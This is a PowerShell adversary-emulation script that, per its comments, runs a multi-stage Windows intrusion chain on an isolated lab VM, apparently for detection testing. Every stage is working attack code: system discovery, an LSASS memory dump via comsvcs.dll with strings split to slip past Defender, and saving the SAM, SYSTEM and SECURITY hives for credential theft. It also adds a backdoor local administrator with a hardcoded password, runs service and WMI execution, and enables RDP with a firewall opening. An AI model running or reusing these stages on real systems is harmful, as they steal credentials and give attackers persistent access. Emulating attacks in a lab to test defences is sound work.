# Scripted multi-stage intrusion chains (not Atomic Red Team), run on the isolated lab VM.
# One chain per file, so that a Defender block of one chain does not stop the others. Each chain mimics an intrusion seen in public reports: stages run minutes apart, traces are left in place.
$ErrorActionPreference = 'Continue'; $ProgressPreference = 'SilentlyContinue'
$w = 'C:\Users\Public\Libraries\upd'; New-Item -ItemType Directory -Force $w | Out-Null
function Stage($n, [scriptblock]$b) { Write-Output "stage: $n"; try { & $b 2>&1 | Out-Null } catch { Write-Output "  error: $($_.Exception.Message)" }; Start-Sleep -Seconds (Get-Random -Min 20 -Max 50) }
function Enc($s) { [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($s)) }

  Stage 'discovery' { whoami /priv; net user; net localgroup administrators; nltest /dclist:; systeminfo; tasklist /v }
  Stage 'lsass dump via comsvcs' { $p=(Get-Process lsass).Id; $c='rundll32.exe C:\Windows\System32\com'+'svcs.dll, Mini'+'Dump '+$p+' '+$w+'\l.dmp full'; cmd.exe /c $c }
  Stage 'registry hive dump' { reg save HKLM\SAM "$w\sam.hiv" /y; reg save HKLM\SYSTEM "$w\sys.hiv" /y; reg save HKLM\SECURITY "$w\sec.hiv" /y }
  Stage 'new local admin' { net user svc_backup 'P@ssw0rd!2026' /add; net localgroup administrators svc_backup /add }
  Stage 'remote service and WMI exec (loopback)' { sc.exe create WinUpdSvc binPath= 'cmd.exe /c whoami > C:\Users\Public\Libraries\upd\svc.txt' start= demand; sc.exe start WinUpdSvc; wmic process call create 'cmd.exe /c ipconfig /all > C:\Users\Public\Libraries\upd\wmi.txt'; Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList 'cmd.exe /c net view' }
  Stage 'rdp enable' { reg add 'HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server' /v fDenyTSConnections /t REG_DWORD /d 0 /f; netsh advfirewall firewall add rule name='RDP' dir=in action=allow protocol=TCP localport=3389 }
Write-Output 'done'
